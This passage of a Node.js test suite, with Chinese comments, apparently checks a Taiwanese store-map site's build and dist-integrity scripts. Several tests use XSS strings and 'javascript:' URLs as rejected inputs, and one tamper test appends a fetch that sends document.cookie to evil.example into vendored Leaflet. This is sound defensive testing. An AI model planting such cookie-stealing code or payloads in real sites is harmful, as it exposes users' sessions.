  assert.match(sectionOf(about, 'privacy'), /街道底圖（圖磚）由 範例圖磚公司（美國） 提供/);
  // check-dist：同一份設定檔下，名稱這一塊沒有問題（只剩 vercel.json 的 CSP 要人工同步）
  const chk = run('scripts/check-dist.mjs', [t.name], { MAP_CONFIG: cfg });
  assert.ok(!/圖磚來源/.test(chk.out), chk.out);
  assert.match(chk.out, /vercel\.json：Content-Security-Policy 缺少與頁面一致的/);
  // 有人把名字寫死回去（或漏改其中一處）：check-dist 要擋
  for (const [from, to, label] of [['勾選時，範例圖磚 的伺服器', '勾選時，OpenStreetMap 的伺服器', '勾選框旁的說明'], ['開底圖時 範例圖磚 會', '開底圖時 OpenStreetMap 會', '常駐短說明'],
    ['會連到 範例圖磚，', '會連到 OpenStreetMap，', '底圖詢問'], ['載入街道底圖（範例圖磚）', '載入街道底圖（OpenStreetMap）', '底圖勾選框的標籤']]) {
    assert.ok(home.includes(from), from);
    writeFileSync(join(t.dir, 'nearby/index.html'), home.replace(from, to));
    const hard = run('scripts/check-dist.mjs', [t.name], { MAP_CONFIG: cfg });
    assert.equal(hard.status, 1);
    assert.match(hard.out, new RegExp(`「附近」頁 #nearby 的${label}（[^）]*）必須寫出圖磚來源「範例圖磚」`), hard.out);
  }
  writeFileSync(join(t.dir, 'nearby/index.html'), home);
  // tiles.name 必填，而且是短的純文字
  for (const name of [undefined, '', ' OpenStreetMap', 'x'.repeat(21), '<b>圖磚</b>', 'A&B', 5]) {
    const doc = JSON.parse(JSON.stringify(other));
    if (name === undefined) delete doc.tiles.name; else doc.tiles.name = name;
    const bad = build({ GEO_DIR: FIXTURE, MAP_CONFIG: configFile(doc) });
    assert.notEqual(bad.status, 0, JSON.stringify(name));
    assert.match(bad.out, /tiles\.name 必須是 1 到 20 個字的純文字/);
  }
});

test('快照檔頭的 osmBase 是外部字串：不是固定的時間格式就不寫進公開的索引檔', () => {
  const withBase = (osmBase) => {
    const dir = join(tmp('luopan-geo-base-'), 'geo');
    cpSync(OSM_DIR, dir, { recursive: true });
    const doc = JSON.parse(readFileSync(join(dir, 'places.json'), 'utf8'));
    writeFileSync(join(dir, 'places.json'), serialize({ ...doc, osmBase }));
    return build({ GEO_DIR: dir });
  };
  // 正常的值原樣帶出去
  const good = withBase('2026-12-24T03:43:06Z');
  assert.equal(good.status, 0, good.out);
  assert.equal(json(good.dir, 'data/geo/index.json').osmBase, '2026-12-24T03:43:06Z');
  assert.ok(!good.out.includes('osmBase'));
  // Date.parse 會接受「任意文字加一個年份」：這種值不可以出現在建置產物的任何地方
  for (const evil of ['<img src=x onerror=alert(9)> 2026', 'December 24, 2026 <script>alert(1)</script>', '2026-12-24', '2026-12-24T03:43:06+08:00', '2026-13-45T99:99:99Z']) {
    const t = withBase(evil);
    assert.equal(t.status, 0, t.out);
    // 兩種處理都可以：整份快照被判定不可用（沒有地圖），或照常輸出但索引裡的 osmBase 是 null
    if (existsSync(join(t.dir, 'data/geo/index.json'))) {
      assert.equal(json(t.dir, 'data/geo/index.json').osmBase, null, evil);
      assert.match(t.out, /osmBase 不是 YYYY-MM-DDTHH:MM:SSZ 格式/);
    } else assert.match(t.out, /不輸出地圖/);
    // 帶標籤的那兩個值：建置產物的任何檔案都不可以出現（其餘三個是長得像日期的字串，建置日本來就會出現在頁面上，只看索引檔）
    for (const f of walk(t.dir).filter((x) => /\.(json|html|js)$/.test(x))) {
      const body = readFileSync(f, 'utf8');
      assert.ok(!body.includes('onerror=alert') && !body.includes('<script>alert(1)') && !(evil.includes('<') && body.includes(evil)), `${f} 含有外部字串`);
    }
  }
});

test('map.config.json 不合格就中止建置：不是 https、含萬用字元、缺少 {z}、其他欄位不對', () => {
  const base = mapConfig();
  const bad = (edit, re) => {
    const doc = JSON.parse(JSON.stringify(base));
    edit(doc);
    const t = build({ GEO_DIR: FIXTURE, MAP_CONFIG: configFile(doc) });
    assert.notEqual(t.status, 0, JSON.stringify(doc));
    assert.match(t.out, re);
    assert.ok(!existsSync(join(t.dir, 'index.html')), '中止時不產生任何頁面');
  };
  bad((d) => { d.tiles.url = 'http://tile.openstreetmap.org/{z}/{x}/{y}.png'; }, /tiles\.url 必須是 https 網址/);
  bad((d) => { d.tiles.url = 'https://*.tile.example.org/{z}/{x}/{y}.png'; }, /不可以含 \* 或 \{s\}/);
  bad((d) => { d.tiles.url = 'https://{s}.tile.example.org/{z}/{x}/{y}.png'; }, /不可以含 \* 或 \{s\}/);
  bad((d) => { d.tiles.url = 'https://tile.openstreetmap.org/{x}/{y}.png'; }, /必須含 \{z\}/);
  bad((d) => { d.tiles.privacyUrl = 'javascript:alert(1)'; }, /tiles\.privacyUrl 必須是 https 網址/);
  bad((d) => { d.tiles.attributionUrl = 'http://example.org/'; }, /tiles\.attributionUrl 必須是 https 網址/);
  bad((d) => { d.tiles.crossOrigin = 'use-credentials'; }, /crossOrigin 必須是/);
  bad((d) => { d.tiles.provider = '<b>x</b>'; }, /tiles\.provider/);
  bad((d) => { d.minZoom = 30; }, /minZoom/);
  bad((d) => { d.bounds = [[26.5, 117.9], [21.7, 122.3]]; }, /bounds/);
  bad((d) => { d.v = 2; }, /v 必須是 1/);
  const broken = build({ GEO_DIR: FIXTURE, MAP_CONFIG: configFile('{ not json') });
  assert.notEqual(broken.status, 0);
  assert.match(broken.out, /map\.config\.json 不是合法的 JSON/);
});

test('game.config.json：off 時 <body data-game="off">；其他值中止建置', () => {
  const off = build({ GEO_DIR: FIXTURE, GAME_CONFIG: configFile({ v: 1, default: 'off' }) });
  assert.equal(off.status, 0, off.out);
  assert.match(read(off.dir, 'index.html'), /<body [^>]* data-game="off">/);
  assert.match(read(off.dir, 'me/index.html'), /<body [^>]* data-game="off">/);
  for (const doc of [{ v: 1, default: 'on' }, { v: 1, default: 'auto' }, { v: 1 }, { v: 2, default: 'ask' }, []]) {
    const t = build({ GEO_DIR: FIXTURE, GAME_CONFIG: configFile(doc) });
    assert.notEqual(t.status, 0, JSON.stringify(doc));
    assert.match(t.out, /game\.config\.json/);
  }
});

test('單頁版加店點：格子是 0.5 度、只有一個 index.html、資產與資料網址不帶查詢字串、有 me.json、沒有無 JS 的替代清單', () => {
  const t = build({ SPA: '1', GEO_DIR: FIXTURE });
  assert.equal(t.status, 0, t.out);
  assert.equal(run('scripts/check-dist.mjs', [t.name]).status, 0);
  assert.deepEqual(walk(t.dir).filter((f) => f.endsWith('.html')).map((f) => f.slice(t.dir.length + 1)), ['index.html']);
  const idx = json(t.dir, 'data/geo/index.json');
  assert.equal(idx.cellE5, 50000);
  assert.deepEqual(readdirSync(join(t.dir, 'data/geo/c')).sort(), Object.keys(idx.cells).map((k) => `${k}.json`).sort());
  assert.ok(idx.cells['243_50'] >= 20, '台北一帶都在同一格');
  const html = read(t.dir, 'index.html');
  assert.ok(!/(?:assets|data)\/[^"'\s]*\?v=/.test(html));
  for (const f of readdirSync(join(t.dir, 'assets')).filter((x) => x.endsWith('.js'))) assert.ok(!/\?v=/.test(read(t.dir, `assets/${f}`)), f);
  assert.ok(html.includes("import('./nearby.js')") === false, '動態匯入在 app.js，不在頁面裡');
  assert.match(read(t.dir, 'assets/app.js'), /import\('\.\/nearby\.js'\)/);
  // 「附近」是單頁版的一頁（#nearby），首頁與主選單的入口都連到它
  const pageDoc = json(t.dir, 'data/pages/nearby.json');
  assert.deepEqual(pageDoc.map((p) => p.path), ['nearby/']);
  assert.match(html, /<section class="nearby-entry" id="nearby-entry"[^>]*>\s*<p>[^<]+<\/p>\s*<a class="btn" href="#nearby">/);
  assert.ok(!html.includes(' id="nearby"'), '首頁沒有和路由同名的 id，直接打開 #nearby 才不會先往下捲');
  assert.match(html, /<nav id="site-nav"[\s\S]*?<a href="#nearby">附近<\/a>/);
  assert.match(read(t.dir, 'assets/app.js'), /if \(body\.dataset\.geo === '1'\) SECTIONS\.push\('nearby'\);/);
  const nearby = nearbyOf(pageDoc[0].main);
  assert.match(nearby, /data-cell-km="50"/);
  assert.ok(text(nearby).includes('約 50 公里見方') && text(nearby).includes('這個預覽版放在第三方環境'));
  assert.ok(!html.includes('id="nearby-nojs"') && !pageDoc[0].main.includes('id="nearby-nojs"'));
  assert.match(html, /<a class="js-only" id="me-link" href="#me">我的羅盤<span id="me-lv"><\/span><\/a>/);
  const me = json(t.dir, 'data/pages/me.json');
  assert.equal(me.length, 1);
  assert.equal(me[0].path, 'me/');
  assert.ok(me[0].main.includes('id="me-app"') && me[0].main.includes('不能兌換'));
  assert.match(read(t.dir, 'assets/app.js'), /const SECTIONS = \[[^\]]*'me'\]/);
});

test('壞資料超過 1%：預設建置成功但不輸出地圖並印警告；GEO_STRICT=1 時中止並說明比例', () => {
  const t = build({ GEO_DIR: 'tests/fixtures/geo-bad' });
  assert.equal(t.status, 0, t.out);
  assert.match(t.out, /不輸出地圖/);
  assert.match(t.out, /3 筆／共 40 筆（7\.50%）/);
  assert.match(t.out, /沒有輸出地圖：快照不可用/);
  assert.ok(!t.out.includes('刷卡回饋5成'), '警告訊息不含快照裡的外部文字');
  const home = read(t.dir, 'index.html');
  assert.ok(!home.includes('id="nearby"') && !existsSync(join(t.dir, 'data/geo')) && !existsSync(join(t.dir, 'assets/vendor')));
  assert.equal(run('scripts/check-dist.mjs', [t.name]).status, 0);
  const strict = build({ GEO_DIR: 'tests/fixtures/geo-bad', GEO_STRICT: '1' });
  assert.notEqual(strict.status, 0);
  assert.match(strict.out, /店點快照不可用，已中止建置（GEO_STRICT=1）：壞掉的資料有 3 筆／共 40 筆（7\.50%），超過 1% 的上限/);
  assert.ok(!existsSync(join(strict.dir, 'index.html')));
  // 示範資料本身沒有壞資料：嚴格模式照樣建置
  const ok = build({ GEO_DIR: FIXTURE, GEO_STRICT: '1' });
  assert.equal(ok.status, 0, ok.out);
  assert.ok(read(ok.dir, 'index.html').includes('id="nearby"'));
  // 結構性錯誤（不是合法的 JSON）也一樣：預設不輸出地圖，嚴格模式中止
  const dir = join(tmp('luopan-geo-broken-'), 'geo');
  mkdirSync(dir);
  writeFileSync(join(dir, 'places.json'), '{"v":1,');
  const broken = build({ GEO_DIR: dir });
  assert.equal(broken.status, 0, broken.out);
  assert.match(broken.out, /結構性錯誤/);
  assert.ok(!read(broken.dir, 'index.html').includes('id="nearby"'));
  assert.notEqual(build({ GEO_DIR: dir, GEO_STRICT: '1' }).status, 0);
});

test('通路從通路表移除：整個通路略過並印警告，其他通路照常；嚴格模式也一樣成功', () => {
  const data = dataCopy((edit) => edit('site/channels.json', (d) => { d.channels = d.channels.filter((c) => c.id !== 'familymart'); }));
  for (const extra of [{}, { GEO_STRICT: '1' }]) {
    const t = build({ DATA_DIR: data, GEO_DIR: join(root, FIXTURE), ...extra });
    assert.equal(t.status, 0, t.out);
    assert.match(t.out, /店點資料：.*familymart.*不在通路表裡.*略過/);
    const idx = json(t.dir, 'data/geo/index.json');
    assert.ok(!idx.channels.some((c) => c.id === 'familymart'));
    assert.ok(idx.channels.some((c) => c.id === 'seven-eleven') && idx.total > 20);
    assert.equal(idx.total, json(fx.dir, 'data/geo/index.json').total - 9);
    assert.ok(!existsSync(join(t.dir, 'data/geo/c/1214_250.json')), '只剩全家的那一格不輸出');
  }
});

test('通路從品牌對照表拿掉：快照裡還留著的列這次建置就不輸出（下架整個通路只改一個檔），其他通路照常；資料夾裡沒有對照表時不過濾', () => {
  const before = json(fx.dir, 'data/geo/index.json');
  assert.ok(before.channels.some((c) => c.id === 'costco'), '示範資料要有好市多');
  const dir = tmp('luopan-geo-nobrand-');
  for (const f of ['places.json', 'areas.json', 'meta.json']) cpSync(join(root, FIXTURE, f), join(dir, f));
  const brands = JSON.parse(readFileSync(join(root, FIXTURE, 'brands.json'), 'utf8'));
  const costco = JSON.parse(readFileSync(join(root, FIXTURE, 'places.json'), 'utf8')).places.filter((p) => p[0] === 'costco').length;
  assert.ok(costco > 0);
  writeFileSync(join(dir, 'brands.json'), JSON.stringify({ ...brands, brands: brands.brands.filter((b) => b.channel !== 'costco') }));
  for (const strict of ['', '1']) {
    const t = build({ GEO_DIR: dir, GEO_STRICT: strict });
    assert.equal(t.status, 0, t.out);
    assert.match(t.out, new RegExp(`通路 costco 不在品牌對照表（brands\\.json）裡，略過它的 ${costco} 筆店點`));
    const idx = json(t.dir, 'data/geo/index.json');
    assert.ok(!idx.channels.some((c) => c.id === 'costco'), '索引裡不該有被拿掉的通路');
    assert.equal(idx.total, before.total - costco);
    assert.deepEqual(idx.channels.map((c) => c.id), before.channels.map((c) => c.id).filter((id) => id !== 'costco'));
    // 格子檔裡也沒有它：每一列的通路索引都落在索引的通路表內，筆數和索引一致
    let n = 0;
    for (const key of Object.keys(idx.cells)) { const cell = json(t.dir, `data/geo/c/${key}.json`); n += cell.p.length; }
    assert.equal(n, idx.total);
    assert.ok(block(read(fx.dir, 'nearby/index.html'), 'nearby-nojs', /<\/section>/).includes('channels/costco/'));
    assert.ok(!block(read(t.dir, 'nearby/index.html'), 'nearby-nojs', /<\/section>/).includes('channels/costco/'), '沒有 JavaScript 的替代清單也不列它');
    assert.equal(run('scripts/check-dist.mjs', [t.name]).status, 0);
  }
  // 資料夾裡沒有對照表：不過濾（簡稱退回 repo 的對照表或通路名稱前兩個字）
  rmSync(join(dir, 'brands.json'));
  const t = build({ GEO_DIR: dir });
  assert.equal(t.status, 0, t.out);
  assert.equal(json(t.dir, 'data/geo/index.json').total, before.total);
  assert.ok(!t.out.includes('不在品牌對照表'));
});

test('validate-site-data：店點快照有完整性問題時預設只印警告、結束碼是 0；GEO_STRICT=1 時失敗', () => {
  const data = dataCopy((edit, dir) => { mkdirSync(join(dir, 'geo')); cpSync(join(root, 'tests/fixtures/geo-bad/places.json'), join(dir, 'geo/places.json')); });
  const soft = run('scripts/validate-site-data.mjs', [], { DATA_DIR: data });
  assert.equal(soft.status, 0, soft.out);
  assert.match(soft.out, /店點資料：有 \d+ 個問題（只是警告/);
  assert.match(soft.out, /座標不在台灣/);
  assert.match(soft.out, /fixture 必須是 false/);
  const strict = run('scripts/validate-site-data.mjs', [], { DATA_DIR: data, GEO_STRICT: '1' });
  assert.equal(strict.status, 1, strict.out);
  assert.match(strict.out, /店點資料：places\.json: 第 \d+ 筆/);
  // 沒有店點資料夾時照常通過；設定檔不合格一律失敗
  const plain = dataCopy();
  assert.equal(run('scripts/validate-site-data.mjs', [], { DATA_DIR: plain }).status, 0);
  const cfg = run('scripts/validate-site-data.mjs', [], { DATA_DIR: plain, GAME_CONFIG: configFile({ v: 1, default: 'on' }) });
  assert.equal(cfg.status, 1);
  assert.match(cfg.out, /game\.config\.json: default 必須是/);
  // 人工維護的種子地名表錯了算失敗
  const seed = dataCopy((edit, dir) => { mkdirSync(join(dir, 'geo')); writeFileSync(join(dir, 'geo/areas.seed.json'), JSON.stringify({ v: 1, src: 'seed', areas: [{ id: 'xiamen', name: '廈門', group: '福建省', lat: 24.48, lng: 118.09, kind: 'city' }] })); });
  const bad = run('scripts/validate-site-data.mjs', [], { DATA_DIR: seed });
  assert.equal(bad.status, 1);
  assert.match(bad.out, /areas\.seed\.json: .*座標不在台灣/);
  assert.match(bad.out, /必須包含 taipei-main-station/);
});

test('repo 裡的種子地名表：格式正確、座標在台灣、含台北車站與 22 個縣市', async () => {
  const { validateAreas } = await import('../scripts/geo-match.mjs');
  const seed = JSON.parse(readFileSync(join(root, 'data/geo/areas.seed.json'), 'utf8'));
  assert.deepEqual(validateAreas(seed, { label: 'areas.seed.json' }), []);
  assert.equal(seed.src, 'seed');
  assert.ok(seed.areas.length >= 35 && seed.areas.length <= 40);
  assert.equal(new Set(seed.areas.map((a) => a.group)).size, 22);
  // 高鐵 12 站：台北站就是台北車站，其餘 11 站各一筆
  assert.equal(seed.areas.filter((a) => a.id.startsWith('thsr-')).length, 11);
  assert.ok(seed.areas.some((a) => a.id === 'taipei-main-station' && a.kind === 'station'));
  for (const a of seed.areas) assert.ok(Number.isInteger(Math.round(a.lat * 100)) && Math.abs(a.lat * 100 - Math.round(a.lat * 100)) < 1e-9 && Math.abs(a.lng * 100 - Math.round(a.lng * 100)) < 1e-9, `${a.id} 座標只寫到小數 2 位`);
  const fixtureAreas = JSON.parse(readFileSync(join(root, FIXTURE, 'areas.json'), 'utf8'));
  assert.deepEqual(validateAreas(fixtureAreas), []);
});

// 查核發現（SEC-2）：原本這種情況建置照常輸出地圖、再由 check-dist 擋下，等於正式站的整條建置失敗（每日重建與之後的部署都被擋）。
// 壞掉的 data/geo 不可以讓正式建置失敗：改成建置時就不輸出地圖並警告；check-dist 的那一條留著當最後防線。
test('示範資料不能上正式站：指定正式網址時建置不輸出地圖（警告，其餘照常，check-dist 通過）；嚴格模式才中止；check-dist 仍是最後防線', () => {
  const t = build({ GEO_DIR: FIXTURE, SITE_URL: 'https://example.com' });
  assert.equal(t.status, 0, t.out);
  assert.match(t.out, /示範資料不上正式站，沒有輸出地圖/);
  assert.match(t.out, /沒有輸出地圖：示範資料不上正式站/);
  assert.ok(!read(t.dir, 'index.html').includes('id="nearby"') && !existsSync(join(t.dir, 'data/geo')) && !existsSync(join(t.dir, 'assets/vendor/leaflet')));
  assert.ok(existsSync(join(t.dir, 'cards/index.html')) && existsSync(join(t.dir, 'me/index.html')), '其餘頁面照常建置');
  const chk = run('scripts/check-dist.mjs', [t.name], { SITE_URL: 'https://example.com' });
  assert.equal(chk.status, 0, chk.out);
  // 代管平台讀到的正式網域也算正式網址（Vercel 的每日重建走的是這一條）
  const v = build({ GEO_DIR: FIXTURE, VERCEL: '1', VERCEL_PROJECT_PRODUCTION_URL: 'example.vercel.app', REPO_URL: 'https://github.com/example/repo' });
  assert.equal(v.status, 0, v.out);
  assert.ok(!read(v.dir, 'index.html').includes('id="nearby"'));
  assert.equal(run('scripts/check-dist.mjs', [v.name], { VERCEL: '1', VERCEL_PROJECT_PRODUCTION_URL: 'example.vercel.app' }).status, 0);
  // 嚴格模式：直接中止
  const strict = build({ GEO_DIR: FIXTURE, SITE_URL: 'https://example.com', GEO_STRICT: '1' });
  assert.notEqual(strict.status, 0);
  assert.match(strict.out, /示範用的虛構店點（fixture），不能用正式網址建置，已中止建置（GEO_STRICT=1）/);
  // 最後防線：示範資料的產出（預設網址建出來的）拿去用正式網址檢查，check-dist 不放行
  const last = run('scripts/check-dist.mjs', [fx.name], { SITE_URL: 'https://shengqian-luopan.vercel.app' });
  assert.equal(last.status, 1);
  assert.match(last.out, /示範用的虛構店點（fixture），不能用正式網址建置上線/);
});

// 查核發現（SEC-1）：check-dist 原本只看 Leaflet 的檔案在不在；產出資料夾裡的 leaflet.js 被改過、或同時改掉程式與 VERSION.json 的提交都過得了。
test('check-dist 重算 Leaflet 各檔的雜湊（寫死的已知值，不讀 VERSION.json）：被改過、少一個、多一個檔都不放行', () => {
  const src = readFileSync(join(root, 'scripts/check-dist.mjs'), 'utf8');
  assert.ok(!src.includes('VERSION.json\'') && !/readFileSync\([^)]*VERSION\.json/.test(src), 'check-dist 不可以從 VERSION.json 讀期望值');
  const known = JSON.parse(readFileSync(join(root, 'src/vendor/leaflet/VERSION.json'), 'utf8')).sha256;
  for (const [f, h] of Object.entries(known)) assert.ok(src.includes(`'${h}'`), `check-dist 要寫死 ${f} 的雜湊`);
  const copy = (mutate) => {
    const name = `dist-test-geo-${process.pid}-tamper-${seq++}`;
    const dir = join(root, name);
    made.push(dir);
    cpSync(osm.dir, dir, { recursive: true });
    mutate(join(dir, 'assets/vendor/leaflet'));
    return run('scripts/check-dist.mjs', [name]);
  };
  assert.equal(copy(() => {}).status, 0, '原封不動的複本要通過');
  const js = copy((d) => appendFileSync(join(d, 'leaflet.js'), '\n;fetch("https://evil.example/?"+document.cookie);\n'));
  assert.equal(js.status, 1);
  assert.match(js.out, /assets\/vendor\/leaflet\/leaflet\.js 的內容和 Leaflet 1\.9\.4 官方發行檔不符/);
  const css = copy((d) => appendFileSync(join(d, 'leaflet.css'), '\n.x{background:url(https://evil.example/a.png)}\n'));
  assert.equal(css.status, 1);
  assert.match(css.out, /leaflet\.css 的內容和 Leaflet 1\.9\.4 官方發行檔不符/);
  const img = copy((d) => writeFileSync(join(d, 'images/marker-icon.png'), 'not the image'));
  assert.equal(img.status, 1);
  assert.match(img.out, /images\/marker-icon\.png 的內容和 Leaflet 1\.9\.4 官方發行檔不符/);
  const gone = copy((d) => rmSync(join(d, 'images/layers.png')));
  assert.equal(gone.status, 1);
  assert.match(gone.out, /缺少 assets\/vendor\/leaflet\/images\/layers\.png/);
  const extra = copy((d) => writeFileSync(join(d, 'extra.js'), 'alert(1)'));
  assert.equal(extra.status, 1);
  assert.match(extra.out, /assets\/vendor\/leaflet\/ 多了清單以外的檔案：extra\.js/);
});

// 查核發現（RP-3）：「正式站沒有聯絡管道就不輸出地圖」原本只看網址是不是預設值；在 Vercel 上讀不到正式網域時網址會退回預設值，
// 於是真實店點的地圖與定位照常輸出，關於頁卻寫「本站目前沒有設定聯絡管道」。
test('聯絡管道：在代管平台上建置（VERCEL、CF_PAGES）即使讀不到正式網域，沒有聯絡管道也不輸出地圖；CI 不算；check-dist 另外擋一次', () => {
  for (const env of [{ VERCEL: '1', CI: '1', VERCEL_ENV: 'production' }, { CF_PAGES: '1' }]) {
    const no = build({ GEO_DIR: OSM_DIR, ...env });
    assert.equal(no.status, 0, no.out);
    assert.match(no.out, /沒有設定聯絡管道，這次建置不輸出地圖/);
    assert.ok(!read(no.dir, 'index.html').includes('id="nearby"') && !existsSync(join(no.dir, 'nearby')) && !existsSync(join(no.dir, 'data/geo')), JSON.stringify(env));
    assert.equal(run('scripts/check-dist.mjs', [no.name], env).status, 0);
    const yes = build({ GEO_DIR: OSM_DIR, ...env, REPO_URL: 'https://github.com/example/repo' });
    assert.equal(yes.status, 0, yes.out);
    assert.ok(read(yes.dir, 'index.html').includes('id="nearby"'), '有聯絡管道就照常輸出');
    assert.equal(run('scripts/check-dist.mjs', [yes.name], env).status, 0);
  }
  // CI（ci.yml 的建置沒有聯絡管道）仍然輸出地圖
  const ci = build({ GEO_DIR: OSM_DIR, CI: '1', GITHUB_ACTIONS: 'true', GEO_STRICT: '1' });
  assert.equal(ci.status, 0, ci.out);
  assert.ok(read(ci.dir, 'index.html').includes('id="nearby"'));
  // check-dist：沒有聯絡管道的產出（本機或 CI 建的）拿到代管平台的環境檢查，不放行
  assert.match(read(osm.dir, 'nearby/index.html').match(/<section[^>]*id="nearby"[^>]*>/)[0], /data-contact=""/);
  const chk = run('scripts/check-dist.mjs', [osm.name], { VERCEL: '1' });
  assert.equal(chk.status, 1);
  assert.match(chk.out, /有「附近」頁但沒有聯絡管道/);
  assert.equal(run('scripts/check-dist.mjs', [osm.name]).status, 0, '不在代管平台上時不擋');
});

// 查核發現（PH-4）：對外提供的地名檔是 OpenStreetMap 的衍生資料，但檔案本身沒有授權與出處欄位，關於頁也沒提到「選地區」的地名表。
test('地名表的授權：管線產生的地名表（src 是 osm）輸出時帶授權與出處，關於頁提到地名；種子與示範資料不掛', () => {
  const dir = tmp('luopan-geo-areas-osm-');
  cpSync(OSM_DIR, dir, { recursive: true });
  const areas = JSON.parse(readFileSync(join(dir, 'areas.json'), 'utf8'));
  writeFileSync(join(dir, 'areas.json'), JSON.stringify({ ...areas, src: 'osm' }));
  const t = build({ GEO_DIR: dir });
  assert.equal(t.status, 0, t.out);
  const out = json(t.dir, 'data/geo/areas.json');
  const idx = json(t.dir, 'data/geo/index.json');
  assert.deepEqual(Object.keys(out), ['v', 'src', 'license', 'licenseUrl', 'attribution', 'source', 'areas']);
  assert.deepEqual([out.src, out.license, out.licenseUrl, out.attribution, out.source], ['osm', 'ODbL-1.0', 'https://opendatacommons.org/licenses/odbl/1-0/', '© OpenStreetMap contributors', 'https://www.openstreetmap.org/copyright']);
  assert.deepEqual([out.license, out.licenseUrl, out.attribution, out.source], [idx.license, idx.licenseUrl, idx.attribution, idx.source], '和索引檔相同');
  assert.equal(out.areas.length, areas.areas.length);
  const about = text(read(t.dir, 'about/index.html'));
  assert.ok(about.includes('實體門市的位置與「選地區」的鄉鎮市區地名來自 OpenStreetMap') && about.includes('店點資料與地名表同樣依 ODbL 提供') && about.includes('同資料夾的 areas.json'));
  assert.equal(run('scripts/check-dist.mjs', [t.name]).status, 0);
  // 種子（本站自編）：不掛 OpenStreetMap 的授權，關於頁也不說地名來自 OpenStreetMap
  const seed = json(osm.dir, 'data/geo/areas.json');
  assert.deepEqual(Object.keys(seed), ['v', 'src', 'areas']);
  assert.equal(seed.src, 'seed');
  const aboutSeed = text(read(osm.dir, 'about/index.html'));
  assert.ok(aboutSeed.includes('實體門市的位置來自 OpenStreetMap') && !aboutSeed.includes('鄉鎮市區地名來自'));
  // 示範資料：就算地名表寫的是 osm 也不掛
  const fdir = tmp('luopan-geo-areas-fx-');
  cpSync(join(root, FIXTURE), fdir, { recursive: true });
  writeFileSync(join(fdir, 'areas.json'), JSON.stringify({ ...areas, src: 'osm' }));
  const f = build({ GEO_DIR: fdir });
  assert.equal(f.status, 0, f.out);
  assert.deepEqual(Object.keys(json(f.dir, 'data/geo/areas.json')), ['v', 'src', 'areas']);
});

test('聯絡管道：正式站沒有聯絡管道就不輸出地圖；設定後關於頁有連結；格式不對中止建置', () => {
  const no = build({ GEO_DIR: OSM_DIR, SITE_URL: 'https://example.com' });
  assert.equal(no.status, 0, no.out);
  assert.match(no.out, /沒有設定聯絡管道，這次建置不輸出地圖/);
  assert.match(no.out, /沒有輸出地圖：沒有聯絡管道/);
  assert.ok(!read(no.dir, 'index.html').includes('id="nearby"') && !existsSync(join(no.dir, 'data/geo')));
  assert.ok(sectionOf(read(no.dir, 'about/index.html'), 'privacy').includes('本站目前沒有設定聯絡管道。'));
  // 嚴格模式也不中止（這不是資料的問題）
  assert.equal(build({ GEO_DIR: OSM_DIR, SITE_URL: 'https://example.com', GEO_STRICT: '1' }).status, 0);

  const mail = build({ GEO_DIR: OSM_DIR, SITE_URL: 'https://example.com', CONTACT_URL: 'mailto:someone@example.com', SITE_OPERATOR: '測試站方', HOSTING_NAME: '測試代管（某國公司）' });
  assert.equal(mail.status, 0, mail.out);
  const home = read(mail.dir, 'index.html');
  assert.ok(home.includes('id="nearby"'));
  assert.match(nearbyOf(read(mail.dir, 'nearby/index.html')), /data-contact="mailto:someone@example\.com"/);
  const privacy = sectionOf(read(mail.dir, 'about/index.html'), 'privacy');
  assert.match(privacy, /本站由測試站方經營。對這一頁的內容或你的資料有疑問，可以從這裡聯絡：<a href="mailto:someone@example\.com">someone@example\.com<\/a>。/);
  assert.match(privacy, /本站由 測試代管（某國公司） 代管。/);
  assert.equal(run('scripts/check-dist.mjs', [mail.name], { SITE_URL: 'https://example.com' }).status, 0);
  assert.match(read(mail.dir, 'about/index.html'), /<a href="https:\/\/example\.com\/data\/geo\/index\.json">https:\/\/example\.com\/data\/geo\/index\.json<\/a>/);

  const repo = build({ GEO_DIR: OSM_DIR, SITE_URL: 'https://example.com', REPO_URL: 'https://github.com/example/repo' });
  assert.equal(repo.status, 0, repo.out);
  assert.ok(read(repo.dir, 'index.html').includes('id="nearby"'));
  assert.match(sectionOf(read(repo.dir, 'about/index.html'), 'privacy'), /可以從這裡聯絡：<a href="https:\/\/github\.com\/example\/repo\/issues" target="_blank" rel="noopener">GitHub 議題（公開） ↗<\/a>。/);
  assert.match(read(repo.dir, 'about/index.html'), /原始快照在 <a href="https:\/\/github\.com\/example\/repo\/tree\/HEAD\/data\/geo"/);

  for (const bad of ['javascript:alert(1)', 'http://example.com/contact', 'mailto:', 'tel:+886000', 'https://exa mple.com']) {
    const t = build({ GEO_DIR: OSM_DIR, CONTACT_URL: bad });
    assert.notEqual(t.status, 0, bad);
    assert.match(t.out, /CONTACT_URL 必須是 https 網址，或 mailto: 加信箱/);
  }
  const long = build({ GEO_DIR: OSM_DIR, SITE_OPERATOR: '長'.repeat(41) });
  assert.notEqual(long.status, 0);
  assert.match(long.out, /SITE_OPERATOR 必須是 40 個字以內的純文字/);
  assert.notEqual(build({ GEO_DIR: OSM_DIR, HOSTING_NAME: '<script>' }).status, 0);
  // 沒有設定代管商名稱時依代管平台的環境變數判斷；都沒有就寫成第三方代管
  assert.ok(sectionOf(read(fx.dir, 'about/index.html'), 'privacy').includes('本站放在第三方的靜態網站代管服務上。'));
  const cf = build({ GEO_DIR: FIXTURE, CF_PAGES: '1' });
  assert.ok(sectionOf(read(cf.dir, 'about/index.html'), 'privacy').includes('本站由 Cloudflare Pages（美國公司） 代管。'));
});

test('Leaflet 原檔：各檔的 SHA-256 與 VERSION.json 相同，而且就是 npm 上 1.9.4 的內容', () => {
  const dir = join(root, 'src/vendor/leaflet');
  const ver = JSON.parse(readFileSync(join(dir, 'VERSION.json'), 'utf8'));
  assert.deepEqual([ver.name, ver.version, ver.license, ver.source], ['leaflet', '1.9.4', 'BSD-2-Clause', 'npm:leaflet@1.9.4']);
  const known = {
    'leaflet.js': 'db49d009c841f5ca34a888c96511ae936fd9f5533e90d8b2c4d57596f4e5641a',
    'leaflet.css': 'a7837102824184820dfa198d1ebcd109ff6d0ff9a2672a074b9a1b4d147d04c6',
    LICENSE: '53e8dc25862014e4324741ca18fbe3611e11d42ef69f59f86ea8c5389647d4cb',
    'images/layers.png': '1dbbe9d028e292f36fcba8f8b3a28d5e8932754fc2215b9ac69e4cdecf5107c6',
    'images/layers-2x.png': '066daca850d8ffbef007af00b06eac0015728dee279c51f3cb6c716df7c42edf',
    'images/marker-icon.png': '574c3a5cca85f4114085b6841596d62f00d7c892c7b03f28cbfa301deb1dc437',
    'images/marker-icon-2x.png': '00179c4c1ee830d3a108412ae0d294f55776cfeb085c60129a39aa6fc4ae2528',
